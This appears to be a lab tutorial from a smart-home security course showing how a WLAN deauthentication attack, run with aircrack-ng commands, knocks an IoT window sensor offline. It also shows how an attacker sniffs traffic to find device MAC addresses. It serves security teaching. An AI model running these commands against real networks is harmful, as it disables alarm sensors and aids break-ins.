# Introduction

One Way to disable an iot device is by disconnecting it from the network. If it cant report a status change, like the opening of a window, our security system cant report the change to the system owner. There are two methods to achieve this, one is to complete block the wlan frequencies with a jammer. But this would lead to a widespread disruption in services and be easily detectable by all in the area. A better solution is to selectively block the single device which monitors the window. For that we can use a maintenance frame in the WLAN protocol. This function allows us to tell a device to disconnect from the network. Since the frame doesn't use any encryption, it can be easily faked. By repeatedly sending this frame we essentially execute a denial of service attack on the iot device and block it from reporting back.

# Prerequisites

1. Your Own test-network with our smart-home example project set up. Never attempt this on a network that you do not own.
2. The Mac address of your iot device and the BSSID (Mac address) of your router from your testnetwork
3. A notebook, preferable with a linux system and wlan capable to simulate the attacker and the linux paket aircrack-ng installed
	You can install it with
	`sudo apt-get install aircrack-ng`

# How to Attack

1. kill all other processes which currently use your wlan adapter.
	`sudo airmon-ng check kill`

2. start the wlan deauthentication attack
	`sudo aireplay-ng -D [WLAN Interface] -0 0 -a [MAC-WLAN (BSSID)] -c [MAC iot-device] `

the iot device  is now blocked. You can stop the attack with strg-c

To get your wlan back after `sudo airmon-ng check kill` use `sudo service NetworkManager restart`.

# Troubleshooting



# How does the attacker do it in the real world?

As you have noticed, to sucessfully attack block the specific device you would need to know the mac adress and the mac adress of the network. For that an atacker would start by Exploring the local networks with a wifi network explorer application. There is a number of free applications available for all Operating systems.

Once the attacker knows the network and channel said network operates on, the atacker can simply start monitoring the local networks with the command

`airmon-ng start [wlan-adapter] [channel]`

and save the data on the local machine with

`airodump-ng -c [channel] --bssid [MAC-WLAN (BSSID)]  -w [filename] [wlan-adapter]`

at home the attacker then can use tools like wireshark to analyze the collected data and identify the desired iot devices. This can even e made easier by corralating data, such as a timestamp when the window was opened. Since the mac adress of the device is not encrypted, it can be simply read and the attacker has now evrything to start the attack.

# Attack prevention

...